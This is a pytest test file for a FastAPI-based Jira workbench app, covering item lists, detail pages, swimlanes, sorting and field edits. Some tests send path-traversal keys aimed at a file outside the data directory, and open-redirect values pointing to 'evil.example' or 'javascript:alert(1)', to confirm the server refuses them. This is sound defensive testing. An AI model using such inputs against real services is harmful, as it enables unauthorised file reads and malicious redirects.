from __future__ import annotations

import html
import json
import re
import threading
from pathlib import Path
from typing import Any
from urllib.parse import unquote_plus

import pytest
from fastapi.testclient import TestClient

import jira_workbench.server
import jira_workbench.service
from jira_workbench.assistant import AssistantResult
from jira_workbench.config import ProjectSettings, WorkbenchConfig
from jira_workbench.metadata import (
    add_local_board,
    load_component_settings,
    set_component_archived,
    write_project_registry,
)
from jira_workbench.server import (
    BULK_EDIT_FORM_ID,
    ISSUE_KEY_PATTERN,
    ITEMS_FILTER_FORM_ID,
    _diff_display_value,
    _parent_pill_options,
    all_items,
    create_app,
)
from jira_workbench.shadow import add_comment, add_link, load_shadow, set_field, set_status_change
from jira_workbench.sync import SyncConfig, build_manifest, read_json, sync_project, write_json
from test_freshdesk import FakeFreshdeskClient, _ticket
from test_metadata import ApiClient
from test_shadow import PushJiraClient
from test_sync import FakeJiraClient


def _icon_select_template_content(response_text: str, widget_html: str) -> str:
    """The Items list's icon-select widgets (type/priority/assignee/
    fixVersions) no longer carry their own option list inline -- it's
    deduped into a shared <template> (see ensure_icon_template/
    _icon_select_options_template_html in server.py) referenced by the
    widget's own data-options-key. This resolves that reference so a test
    can still assert on what the dropdown's options actually contain."""
    match = re.search(r'data-options-key="([^"]*)"', widget_html)
    assert match, f"widget has no data-options-key: {widget_html!r}"
    key = html.unescape(match.group(1))
    template_start = response_text.index(f'<template id="tpl-{key}"')
    content_start = response_text.index(">", template_start) + 1
    content_end = response_text.index("</template>", content_start)
    return response_text[content_start:content_end]


def _icon_select_current_values(widget_html: str) -> list[str]:
    """The current value(s) an Items-list icon-select trigger carries, from
    its own data-current attribute (a JSON array either way, single- or
    multi-select) -- the shared template itself never bakes in a selected/
    checked state (see jiraWbPopulateMenu's own docstring), so a test
    checking "is this row's value marked as selected" has to read it from
    here instead of a "selected"/"checked" attribute in the HTML."""
    import json as _json

    match = re.search(r'data-current="([^"]*)"', widget_html)
    assert match, f"widget has no data-current: {widget_html!r}"
    return _json.loads(html.unescape(match.group(1)))


def _synced_client(tmp_path: Path, config: WorkbenchConfig | None = None) -> TestClient:
    sync_project(
        SyncConfig(project="SAT", component_field="customfield_10071", jira_dir=tmp_path),
        FakeJiraClient(),
        progress=None,
    )
    default_config = WorkbenchConfig(
        projects=(ProjectSettings(key="SAT", default=True, component_field="customfield_10071"),)
    )
    return TestClient(create_app(tmp_path, config or default_config))


def _synced_client_with_freshdesk(
    tmp_path: Path, *, tickets: dict[int, dict] | None = None, sync_jira: bool = True
) -> TestClient:
    """A client backed by both a synced Jira project and a synced Freshdesk
    source in the same jira_dir -- for exercising the Items list/Detail
    page's source dispatch (see the "Freshdesk as a second source" plan).
    `sync_jira=False` simulates a Freshdesk-only setup with no Jira
    manifest.json at all."""
    from jira_workbench.config import FreshdeskSettings
    from jira_workbench.freshdesk import sync_freshdesk_source

    if sync_jira:
        sync_project(
            SyncConfig(project="SAT", component_field="customfield_10071", jira_dir=tmp_path),
            FakeJiraClient(),
            progress=None,
        )
    freshdesk_settings = FreshdeskSettings(slug="freshdesk", domain="acme", api_key="key")
    sync_freshdesk_source(
        freshdesk_settings, tmp_path, FakeFreshdeskClient(tickets or {1: _ticket(1), 2: _ticket(2)}), progress=None
    )
    config = WorkbenchConfig(
        projects=(ProjectSettings(key="SAT", default=True, component_field="customfield_10071"),) if sync_jira else (),
        freshdesk_sources=(freshdesk_settings,),
    )
    return TestClient(create_app(tmp_path, config))


def test_all_items_reflects_a_shadow_write_on_the_very_next_call(tmp_path: Path) -> None:
    # all_items() reads straight through to load_manifest_items on every
    # call (no cache to go stale) -- a field edit must be visible
    # immediately.
    sync_project(
        SyncConfig(project="SAT", component_field="customfield_10071", jira_dir=tmp_path),
        FakeJiraClient(),
        progress=None,
    )
    config = WorkbenchConfig(projects=(ProjectSettings(key="SAT", default=True, component_field="customfield_10071"),))

    items = all_items(tmp_path, config)
    assert next(item for item in items if item["key"] == "SAT-1")["priority"] == "Medium"

    set_field(tmp_path, "SAT-1", "priority", "High")

    items_after = all_items(tmp_path, config)
    assert next(item for item in items_after if item["key"] == "SAT-1")["priority"] == "High"


def test_all_items_reflects_a_resync_on_the_very_next_call(tmp_path: Path) -> None:
    # build_manifest (a full jira-wb sync, or the post-push refresh) must
    # be visible immediately too -- a newly synced issue should show up on
    # the very next all_items() call.
    sync_project(
        SyncConfig(project="SAT", component_field="customfield_10071", jira_dir=tmp_path),
        FakeJiraClient(),
        progress=None,
    )
    config = WorkbenchConfig(projects=(ProjectSettings(key="SAT", default=True, component_field="customfield_10071"),))
    all_items(tmp_path, config)

    write_json(
        tmp_path / "components/other/SAT-3/issue.json",
        {"key": "SAT-3", "fields": {"summary": "A new issue", "issuetype": {"name": "Task"}, "status": {"name": "Open"}}},
    )
    build_manifest(tmp_path)

    items_after = all_items(tmp_path, config)
    assert any(item["key"] == "SAT-3" for item in items_after)


def test_all_items_reflects_a_fix_version_rename_on_the_very_next_call(tmp_path: Path) -> None:
    from jira_workbench.metadata import cache_versions

    sync_project(
        SyncConfig(project="SAT", component_field="customfield_10071", jira_dir=tmp_path),
        FakeJiraClient(),
        progress=None,
    )
    config = WorkbenchConfig(projects=(ProjectSettings(key="SAT", default=True, component_field="customfield_10071"),))
    cache_versions(tmp_path, "SAT", [{"id": "10000", "name": "v1"}])
    (issue_path,) = tmp_path.glob("components/*/SAT-1/issue.json")
    issue = read_json(issue_path)
    issue["fields"]["fixVersions"] = [{"id": "10000", "name": "v1"}]
    write_json(issue_path, issue)
    build_manifest(tmp_path, "customfield_10071")

    items = all_items(tmp_path, config)
    assert next(item for item in items if item["key"] == "SAT-1")["fixVersion"] == "v1"

    cache_versions(tmp_path, "SAT", [{"id": "10000", "name": "v1-renamed"}])

    items_after = all_items(tmp_path, config)
    assert next(item for item in items_after if item["key"] == "SAT-1")["fixVersion"] == "v1-renamed"


def test_list_items_returns_every_synced_item(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.get("/api/items")

    assert response.status_code == 200
    payload = response.json()
    assert payload["count"] == 2
    assert {item["key"] for item in payload["items"]} == {"SAT-1", "SAT-2"}


def test_list_items_filters_by_component(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.get("/api/items", params={"component": "API Team"})

    payload = response.json()
    assert payload["count"] == 1
    assert payload["items"][0]["key"] == "SAT-1"


def test_list_items_filters_by_search_pattern(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.get("/api/items", params={"pattern": "SAT-2"})

    payload = response.json()
    assert payload["count"] == 1
    assert payload["items"][0]["key"] == "SAT-2"


def test_list_items_missing_manifest_returns_404(tmp_path: Path) -> None:
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    response = client.get("/api/items")

    assert response.status_code == 404


def test_get_item_returns_issue_and_empty_comments_and_attachments(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.get("/api/items/SAT-2")

    assert response.status_code == 200
    payload = response.json()
    assert payload["issue"]["key"] == "SAT-2"
    assert payload["issue"]["fields"]["summary"] == "Summary for SAT-2"
    assert payload["comments"] == []
    assert payload["attachments"] == []


def test_get_item_reflects_local_shadow_edits(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)
    set_field(tmp_path, "SAT-1", "summary", "Edited locally")

    response = client.get("/api/items/SAT-1")

    assert response.json()["issue"]["fields"]["summary"] == "Edited locally"


def test_get_item_reflects_staged_comment_changes(tmp_path: Path) -> None:
    # Regression (#52 review): the API returned shadow-merged fields but the raw
    # comments.json, ignoring staged comment adds/edits/deletes the HTML page shows.
    from jira_workbench.shadow import delete_comment, edit_comment
    from jira_workbench.sync import find_existing_issue

    client = _synced_client(tmp_path)
    issue_dir = find_existing_issue(tmp_path / "components", "SAT-1").parent
    write_json(
        issue_dir / "comments.json",
        {
            "comments": [
                {"id": "10", "body": "first", "created": "2026-01-01T00:00:00Z"},
                {"id": "11", "body": "second", "created": "2026-01-02T00:00:00Z"},
            ]
        },
    )
    delete_comment(tmp_path, "SAT-1", "10")
    edit_comment(tmp_path, "SAT-1", "11", "second, edited")
    add_comment(tmp_path, "SAT-1", "staged reply")

    comments = client.get("/api/items/SAT-1").json()["comments"]

    states = {row["body"]: row["state"] for row in comments}
    assert states == {"first": "pending-delete", "second, edited": "edited", "staged reply": "local-new"}


def test_get_item_not_found_returns_404(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.get("/api/items/SAT-999")

    assert response.status_code == 404


def test_get_item_rejects_path_traversal_key(tmp_path: Path) -> None:
    jira_dir = tmp_path / "jira"
    (jira_dir / "components" / "compA" / "SAT-1").mkdir(parents=True)
    (jira_dir / "components" / "compA" / "SAT-1" / "issue.json").write_text('{"key": "SAT-1"}')
    outside = tmp_path / "outside"
    outside.mkdir()
    (outside / "issue.json").write_text('{"secret": "leaked"}')
    client = TestClient(create_app(jira_dir, WorkbenchConfig()))

    response = client.get("/api/items/..%2F..%2Foutside")

    assert response.status_code == 404
    assert "leaked" not in response.text


def test_issue_key_pattern_accepts_real_keys_and_rejects_traversal_attempts() -> None:
    # find_existing_issue's glob-based lookup turns out to already be safe
    # against a "../../x" key on its own (glob doesn't resolve ".." the way
    # a direct path join would) -- this is what actually guards the
    # ISSUE_KEY_PATTERN check itself, independent of that incidental safety,
    # since a future refactor (e.g. passing a component_hint, which does do
    # a direct path join) could reintroduce a real traversal otherwise.
    assert ISSUE_KEY_PATTERN.match("SAT-741")
    assert not ISSUE_KEY_PATTERN.match("../../outside")
    assert not ISSUE_KEY_PATTERN.match("SAT-741/../../outside")
    assert not ISSUE_KEY_PATTERN.match("")


def test_meta_versions_endpoint_returns_cached_versions(tmp_path: Path) -> None:
    write_json(
        tmp_path / "meta/SAT/versions.json",
        {"project": "SAT", "versions": [{"id": "1", "name": "helm-chart-sa 3.4.0", "released": False}]},
    )
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    response = client.get("/api/meta/versions", params={"project": "SAT"})

    assert response.status_code == 200
    versions = response.json()["versions"]
    assert [version["name"] for version in versions] == ["helm-chart-sa 3.4.0"]


def test_meta_versions_endpoint_missing_returns_404(tmp_path: Path) -> None:
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    response = client.get("/api/meta/versions", params={"project": "SAT"})

    assert response.status_code == 404


def test_meta_components_endpoint_uses_manifest_usage_summary(tmp_path: Path) -> None:
    write_json(
        tmp_path / "manifest.json",
        {
            "components": [{"component": "helm-chart", "count": 2}],
            "workItems": [
                {"key": "SAT-1", "component": "helm-chart", "status": "To Do"},
                {"key": "SAT-2", "component": "helm-chart", "status": "Done"},
            ],
        },
    )
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    response = client.get("/api/meta/components")

    assert response.status_code == 200
    components = response.json()["components"]
    assert [component["component"] for component in components] == ["helm-chart"]


def test_meta_components_endpoint_uses_configured_custom_field(tmp_path: Path) -> None:
    write_json(
        tmp_path / "meta/SAT/customfield_10071-options.json",
        {"project": "SAT", "field": "customfield_10071", "options": [{"id": "10114", "value": "helm-chart"}]},
    )
    config = WorkbenchConfig(
        projects=(ProjectSettings(key="SAT", default=True, component_field="customfield_10071"),)
    )
    client = TestClient(create_app(tmp_path, config))

    response = client.get("/api/meta/components", params={"project": "SAT"})

    assert response.status_code == 200
    components = response.json()["components"]
    assert [component["value"] for component in components] == ["helm-chart"]


def test_meta_boards_endpoint_returns_cached_boards(tmp_path: Path) -> None:
    write_json(
        tmp_path / "meta/SAT/boards.json",
        {"project": "SAT", "boards": [{"id": "1", "name": "SAT board", "supported": True}]},
    )
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    response = client.get("/api/meta/boards", params={"project": "SAT"})

    assert response.status_code == 200
    boards = response.json()["boards"]
    assert [board["name"] for board in boards] == ["SAT board"]


def test_meta_boards_endpoint_missing_returns_404(tmp_path: Path) -> None:
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    response = client.get("/api/meta/boards", params={"project": "SAT"})

    assert response.status_code == 404


def test_items_page_renders_synced_items(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.get("/")

    assert response.status_code == 200
    assert response.headers["content-type"].startswith("text/html")
    assert '<a href="/items/SAT-1">SAT-1</a>' in response.text
    assert '<a href="/items/SAT-2">SAT-2</a>' in response.text


def test_items_page_filters_by_component(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.get("/", params={"component": "API Team"})

    assert "SAT-1" in response.text
    assert "SAT-2" not in response.text


def test_items_page_missing_manifest_shows_friendly_message_not_an_error(tmp_path: Path) -> None:
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    response = client.get("/")

    assert response.status_code == 200
    assert "jira-wb sync" in response.text


def test_items_page_self_heals_a_bootstrapped_but_never_reindexed_index(tmp_path: Path) -> None:
    # Regression: index.db can exist (bootstrapped -- sources/users rows
    # created just by opening a connection) without ever having been
    # populated by an actual reindex, e.g. a jira_dir where the server was
    # started but `jira-wb sync`/`db reindex` was never run since. The
    # SQL-only fast path (filtered_manifest_items/field_counts/count_items)
    # has no per-item file fallback the way load_manifest_items does, so
    # left unchecked this rendered "0 of 0 synced items match" instead of
    # the real, already-synced data manifest.json says exists.
    from jira_workbench import db

    sync_project(
        SyncConfig(project="SAT", component_field="customfield_10071", jira_dir=tmp_path),
        FakeJiraClient(),
        progress=None,
    )
    # Simulate "index.db was bootstrapped but never reindexed" by clearing
    # the items table a real sync just populated, without touching
    # manifest.json or the synced issue.json files themselves.
    conn = db.connect(tmp_path)
    try:
        conn.execute("DELETE FROM items")
        conn.commit()
    finally:
        conn.close()
    assert db.count_items(tmp_path) == 0

    config = WorkbenchConfig(projects=(ProjectSettings(key="SAT", default=True, component_field="customfield_10071"),))
    client = TestClient(create_app(tmp_path, config))

    response = client.get("/")

    assert response.status_code == 200
    assert "SAT-1" in response.text
    assert "of 0 synced items" not in response.text
    assert db.count_items(tmp_path) > 0  # self-healed for the next request too


def test_item_detail_page_renders_fields_and_comments(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.get("/items/SAT-1")

    assert response.status_code == 200
    assert "Summary for SAT-1" in response.text
    assert "API Team" in response.text
    assert "comment" in response.text  # SAT-1's fixture comment body


def test_item_detail_page_without_comments_says_so(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.get("/items/SAT-2")

    assert "No comments." in response.text


def test_item_detail_page_not_found_returns_404(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.get("/items/SAT-999")

    assert response.status_code == 404


def test_item_detail_page_rejects_path_traversal_key(tmp_path: Path) -> None:
    jira_dir = tmp_path / "jira"
    (jira_dir / "components" / "compA" / "SAT-1").mkdir(parents=True)
    (jira_dir / "components" / "compA" / "SAT-1" / "issue.json").write_text('{"key": "SAT-1"}')
    outside = tmp_path / "outside"
    outside.mkdir()
    (outside / "issue.json").write_text('{"secret": "leaked"}')
    client = TestClient(create_app(jira_dir, WorkbenchConfig()))

    response = client.get("/items/..%2F..%2Foutside")

    assert response.status_code == 404
    assert "leaked" not in response.text


def _pushable_config() -> WorkbenchConfig:
    return WorkbenchConfig(
        projects=(ProjectSettings(key="SAT", default=True, component_field="customfield_10071"),),
        jira_url="https://example.atlassian.net",
        jira_email="user@example.com",
        jira_api_token="token",
    )


def test_item_detail_page_has_multiple_forms_unlike_items_and_meta_pages(tmp_path: Path) -> None:
    # Detail needs many independent small POST forms (one per editable
    # field, one per comment, revert/push) -- page()'s form_wrapped=False
    # deliberately drops the single shared <form> every other page uses,
    # since HTML forbids nesting a <form> inside another <form>. The outer
    # layout wrapper must actually be a <div>, not a <form> -- a plain
    # count of "<form" occurrences can't tell a legal sibling form apart
    # from an illegal nested one, so this checks the wrapper tag directly.
    client = _synced_client(tmp_path)

    response = client.get("/items/SAT-1")

    assert response.text.count("<form") > 1
    assert '<div class="layout">' in response.text
    assert '<form method="get" class="layout">' not in response.text


def test_items_page_has_the_filter_form_plus_one_per_editable_row(tmp_path: Path) -> None:
    # The single-shared-form design ended once per-row field-edit widgets
    # needed their own independent POST forms (HTML forbids nesting a
    # <form> in another) -- one filter <form>, one small form per editable
    # field per row (Type/Status/Component/Summary/Priority/Assignee/Fix
    # versions = 7 widgets x 2 items here), the bulk-edit bar's own one
    # shared form (every row's own bulk-select checkbox submits into it via
    # form="...", not by living inside it -- see BULK_EDIT_FORM_ID), plus
    # the sidebar's own Goto quick-jump form (present on every page).
    client = _synced_client(tmp_path)

    response = client.get("/")

    assert response.text.count("<form") == 2 + 1 + 7 * 2
    assert '<div class="layout">' in response.text


def test_items_page_row_widget_posts_to_that_rows_own_fields_route(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.get("/")

    assert 'action="/items/SAT-1/fields"' in response.text
    assert 'action="/items/SAT-2/fields"' in response.text


def test_items_page_edit_from_the_list_actually_persists(tmp_path: Path) -> None:
    # The row widget posts to the exact same route the Detail page uses --
    # no new backend endpoint, just new markup pointing at it.
    client = _synced_client(tmp_path)

    response = client.post("/items/SAT-1/fields", data={"field": "priority", "value": "High"}, follow_redirects=False)

    assert response.status_code == 303
    assert load_shadow(tmp_path, "SAT-1")["fields"]["priority"] == {"name": "High"}


def test_items_page_read_only_project_rows_keep_the_plain_icon_not_a_widget(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)
    write_project_registry(tmp_path, (ProjectSettings(key="SAT", read_only=True),))

    response = client.get("/")

    assert 'action="/items/SAT-1/fields"' not in response.text
    assert 'class="pill-select-cell"' in response.text  # cells still there, just not editable
    assert 'class="pill-select"' not in response.text


def test_items_page_options_are_scoped_per_row_project(tmp_path: Path) -> None:
    # Two projects with different observed types on screen at once -- each
    # row's widget must only offer its own project's types, not the union.
    sync_project(
        SyncConfig(project="SAT", component_field="customfield_10071", jira_dir=tmp_path),
        FakeJiraClient(),
        progress=None,
    )
    write_json(
        tmp_path / "components/other-project/PLAT-1/issue.json",
        {"key": "PLAT-1", "fields": {"summary": "A PLAT epic", "issuetype": {"name": "Epic"}, "status": {"name": "Open"}}},
    )
    build_manifest(tmp_path)
    config = WorkbenchConfig(
        projects=(
            ProjectSettings(key="SAT", default=True, component_field="customfield_10071"),
            ProjectSettings(key="PLAT"),
        )
    )
    client = TestClient(create_app(tmp_path, config))

    response = client.get("/")

    sat_form_start = response.text.index('action="/items/SAT-1/fields"')
    sat_type_start = response.text.index('name="field" value="type"', sat_form_start)
    sat_type_widget = response.text[sat_type_start : sat_type_start + 600]
    assert "Epic" not in sat_type_widget

    plat_form_start = response.text.index('action="/items/PLAT-1/fields"')
    plat_type_start = response.text.index('name="field" value="type"', plat_form_start)
    plat_type_widget = response.text[plat_type_start : plat_type_start + 600]
    assert "Epic" in plat_type_widget
    assert "Task" not in plat_type_widget


def test_items_page_status_component_assignee_summary_fixversion_are_editable(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.get("/")

    # Status posts to its own /items/{key}/status route (matching the
    # Detail page); the rest share the generic /items/{key}/fields route.
    assert 'action="/items/SAT-1/status"' in response.text
    for field in ("customfield_10071", "assignee", "fixVersions", "summary"):
        assert f'name="field" value="{field}"' in response.text, field


def test_items_page_status_widget_reveals_a_resolution_dropdown_on_done_transition(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.get("/")

    status_start = response.text.index('action="/items/SAT-1/status"')
    status_widget = response.text[status_start : status_start + 1800]
    assert 'class="pill-select"' in status_widget
    assert 'name="status"' in status_widget
    assert 'class="resolution-picker"' in status_widget
    assert 'name="resolution"' in status_widget
    assert "prompt(" not in status_widget


def test_items_page_resolution_dropdown_lists_observed_resolutions(tmp_path: Path) -> None:
    # No hardcoded resolution list -- these come from whatever resolutions
    # this Jira instance's own already-closed issues actually carry, the
    # same local-observation pattern every other dropdown on this page
    # (status/priority/component/assignee options) already uses.
    client = _synced_client(tmp_path)
    write_json(
        tmp_path / "components/other/SAT-3/issue.json",
        {
            "key": "SAT-3",
            "fields": {
                "summary": "An old closed bug",
                "issuetype": {"name": "Bug"},
                "status": {"name": "Done", "statusCategory": {"key": "done"}},
                "resolution": {"name": "Won't Do"},
            },
        },
    )
    build_manifest(tmp_path)

    response = client.get("/")

    status_start = response.text.index('action="/items/SAT-1/status"')
    status_widget = response.text[status_start : status_start + 1800]
    resolution_widget = status_widget[status_widget.index('class="resolution-picker"') :]
    options_html = _icon_select_template_content(response.text, resolution_widget)
    assert 'data-value="Won&#x27;t Do"' in options_html
    assert '<div class="pill-select-option" role="option" data-value=""' in options_html  # explicit "clear" option


def test_items_page_editing_a_row_field_persists(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.post("/items/SAT-1/fields", data={"field": "assignee", "value": "Alex"}, follow_redirects=False)

    assert response.status_code == 303
    assert load_shadow(tmp_path, "SAT-1")["fields"]["assignee"] == "Alex"


def test_items_page_component_field_option_never_shows_unassigned_sentinel(tmp_path: Path) -> None:
    # SAT-2 has no component (its manifest entry falls back to the real
    # on-disk "_unassigned" sync sentinel) -- it must never leak as a
    # visible option or as the current value in the Component editor.
    client = _synced_client(tmp_path)

    response = client.get("/")

    component_start = response.text.index('name="field" value="customfield_10071"', response.text.index("SAT-2"))
    component_widget = response.text[component_start : component_start + 500]
    assert "_unassigned" not in component_widget


def test_items_page_swimlane_selector_present_in_sidebar(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.get("/")

    aside = response.text[response.text.index("<aside") : response.text.index("</aside>")]
    assert f'<select name="swimlane" id="sidebar-swimlane" form="{ITEMS_FILTER_FORM_ID}"' in aside
    for mode in ("None", "Epic", "Version", "Component", "Board", "Assignee"):
        assert f">{mode}</option>" in aside


def test_items_page_swimlane_groups_rows_with_a_header(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)
    # SAT-1 has a component ("API Team"), SAT-2 doesn't.
    response = client.get("/", params={"swimlane": "component"})

    assert response.text.count('class="swimlane-header"') == 2
    api_team_header = response.text.index(">API Team</td>")
    unassigned_header = response.text.index(">(none)</td>")
    sat1_row = response.text.index("SAT-1")
    sat2_row = response.text.index("SAT-2")
    # Each item's row must appear after its own lane's header.
    assert api_team_header < sat1_row
    assert unassigned_header < sat2_row


def test_items_page_swimlane_groups_rows_by_assignee(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)
    # FakeJiraClient assigns every synced issue to "Serge Colle", so both
    # SAT-1 and SAT-2 land in the same lane.
    response = client.get("/", params={"swimlane": "assignee"})

    assert response.text.count('class="swimlane-header"') == 1
    assignee_header = response.text.index(">Serge Colle</td>")
    assert assignee_header < response.text.index("SAT-1")
    assert assignee_header < response.text.index("SAT-2")


def test_items_page_swimlane_groups_unassigned_rows_under_none(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)
    set_field(tmp_path, "SAT-2", "assignee", "")

    response = client.get("/", params={"swimlane": "assignee"})

    assert response.text.count('class="swimlane-header"') == 2
    assignee_header = response.text.index(">Serge Colle</td>")
    unassigned_header = response.text.index(">(none)</td>")
    assert assignee_header < response.text.index("SAT-1")
    assert unassigned_header < response.text.index("SAT-2")


def test_items_page_swimlane_none_has_no_group_headers(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.get("/")

    assert 'class="swimlane-header"' not in response.text


def test_items_page_defaults_to_latest_key_first_when_nothing_is_sorted(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.get("/")

    # SAT-2 has a higher issue number than SAT-1 -- with no column
    # explicitly clicked, the list should still default to showing the
    # most recently created issue first, not arbitrary manifest order.
    assert response.text.index("SAT-2") < response.text.index("SAT-1")


def test_items_page_first_click_on_a_column_sorts_descending(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.get("/")

    assignee_header = re.search(r'<th><a href="([^"]*)">Assignee</a></th>', response.text)
    assert assignee_header is not None
    href = html.unescape(assignee_header.group(1))
    assert "sort=assignee" in href
    assert "dir=desc" in href


def test_items_page_second_click_on_the_sorted_column_flips_to_ascending(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.get("/", params={"sort": "assignee", "dir": "desc"})

    assignee_header = re.search(r'<th><a href="([^"]*)">Assignee[^<]*</a></th>', response.text)
    assert assignee_header is not None
    href = html.unescape(assignee_header.group(1))
    assert "sort=assignee" in href
    assert "dir=asc" in href


def test_items_page_row_widgets_carry_return_to_the_current_list_url(tmp_path: Path) -> None:
    # Every row widget posts to the same /items/{key}/fields or /status
    # route the Detail page uses, whose default redirect target is the
    # Detail page itself -- a list-row edit needs to instead carry the
    # list's own current URL (filters and all) along as a hidden field so
    # the route can send the user back to the list, not into "view mode".
    client = _synced_client(tmp_path)

    response = client.get("/", params={"swimlane": "component"})

    assert 'name="return_to" value="/?' in response.text
    return_to_start = response.text.index('name="return_to" value="') + len('name="return_to" value="')
    return_to_end = response.text.index('"', return_to_start)
    return_to_value = html.unescape(response.text[return_to_start:return_to_end])
    assert "swimlane=component" in return_to_value


def test_items_page_row_field_edit_redirects_back_to_the_list(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.post(
        "/items/SAT-1/fields",
        data={"field": "priority", "value": "High", "return_to": "/?project=SAT&swimlane=component"},
        follow_redirects=False,
    )

    assert response.status_code == 303
    location = response.headers["location"]
    assert location.startswith("/?project=SAT&swimlane=component&")
    assert "flash=" in location


def test_items_page_status_change_redirects_back_to_the_list(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.post(
        "/items/SAT-1/status",
        data={"status": "In Progress", "return_to": "/?project=SAT"},
        follow_redirects=False,
    )

    assert response.status_code == 303
    assert response.headers["location"].startswith("/?project=SAT&")


@pytest.mark.parametrize("return_to", ["//evil.example/", "https://evil.example/", "/\\evil.example", "javascript:alert(1)"])
@pytest.mark.parametrize(
    ("path", "data", "fallback"),
    [
        ("/items/SAT-1/fields", {"field": "priority", "value": "High"}, "/items/SAT-1?"),
        ("/items/SAT-1/status", {"status": "In Progress"}, "/items/SAT-1?"),
        ("/items/push-all", {}, "/?"),
    ],
)
def test_write_routes_ignore_a_non_local_return_to(
    tmp_path: Path, path: str, data: dict[str, str], fallback: str, return_to: str
) -> None:
    # return_to is request-supplied; redirecting to it unchecked is an open
    # redirect. Only a local path is followed, otherwise the route's own default.
    client = _synced_client(tmp_path)

    response = client.post(path, data={**data, "return_to": return_to}, follow_redirects=False)

    assert response.status_code == 303
    assert response.headers["location"].startswith(fallback)


def test_items_page_field_edit_without_return_to_still_goes_to_detail(tmp_path: Path) -> None:
    # The Detail page's own forms never send return_to -- must keep
    # redirecting there, unchanged, when the field is absent.
    client = _synced_client(tmp_path)

    response = client.post("/items/SAT-1/fields", data={"field": "priority", "value": "High"}, follow_redirects=False)

    assert response.status_code == 303
    assert response.headers["location"].startswith("/items/SAT-1?")


def test_items_page_swimlane_header_is_clickable_to_collapse(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.get("/", params={"swimlane": "component"})

    assert 'class="swimlane-header" data-lane=' in response.text
    assert 'onclick="jiraWbToggleSwimlane(this)"' in response.text
    assert "function jiraWbToggleSwimlane" in response.text


def test_items_page_swimlane_script_absent_when_ungrouped(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.get("/")

    assert "jiraWbToggleSwimlane" not in response.text


def test_items_page_swimlane_header_carries_its_own_lane_label(tmp_path: Path) -> None:
    # data-lane is the persistence key jiraWbToggleSwimlane's localStorage
    # write/restore logic reads -- must be the same text as the header's
    # own visible label so a collapsed lane can be found again after reload.
    client = _synced_client(tmp_path)

    response = client.get("/", params={"swimlane": "component"})

    assert '<tr class="swimlane-header" data-lane="API Team" onclick="jiraWbToggleSwimlane(this)">' in response.text


def test_items_page_items_table_carries_board_and_swimlane_for_collapse_persistence(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.get("/", params={"board": "Modified Items", "swimlane": "none"})

    # Modified Items hard-forces swimlane grouping off (see MODIFIED_BOARD_NAME
    # handling), so the table's own data-swimlane must reflect that ("none"),
    # not whatever the query string asked for.
    assert 'id="items-table" data-board="Modified Items" data-swimlane="none"' in response.text


def test_items_page_swimlane_restore_script_resets_state_when_mode_differs(tmp_path: Path) -> None:
    # Not a browser test (no localStorage here) -- just confirms the reset
    # branch (stored.mode !== current mode -> re-write as collapsed: [])
    # and the per-board storage key derivation are both present in the
    # emitted script, since that's the actual mechanism "reset when the
    # swimlane changes" and "state is scoped per board" rely on.
    client = _synced_client(tmp_path)

    response = client.get("/", params={"swimlane": "component"})

    assert "stored.mode !== jiraWbSwimlaneMode()" in response.text
    assert "'jiraWbSwimlaneCollapse:' + (table ? table.dataset.board : '')" in response.text


def test_items_page_new_issue_is_a_plus_icon_below_the_table(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.get("/")

    assert 'class="new-issue-fab" title="Create a new Jira issue">+</a>' in response.text
    assert 'href="/items/new?return_to=' in response.text
    assert ">New issue<" not in response.text
    assert response.text.index('class="new-issue-fab"') > response.text.index("</table>")


def test_items_page_save_filter_persists_swimlane(tmp_path: Path) -> None:
    config_path = tmp_path / "config.toml"
    client = TestClient(create_app(tmp_path, WorkbenchConfig(), config_path))

    response = client.post("/save-filter", data={"swimlane": "epic"}, follow_redirects=False)

    assert response.status_code == 303
    assert "swimlane=epic" in response.headers["location"]
    from jira_workbench.config import load_config

    assert load_config(config_path).view_swimlane == "epic"


def test_items_page_bare_reload_remembers_last_view_via_cookie(tmp_path: Path) -> None:
    # Reloading (a bare "/" nav) previously always snapped back to
    # config.toml's saved defaults, even right after picking a different
    # swimlane -- LAST_VIEW_COOKIE is what a plain reload should now read
    # back instead.
    client = _synced_client(tmp_path)

    client.get("/", params={"swimlane": "component"})
    response = client.get("/")

    assert '<option value="component" selected>Component</option>' in response.text


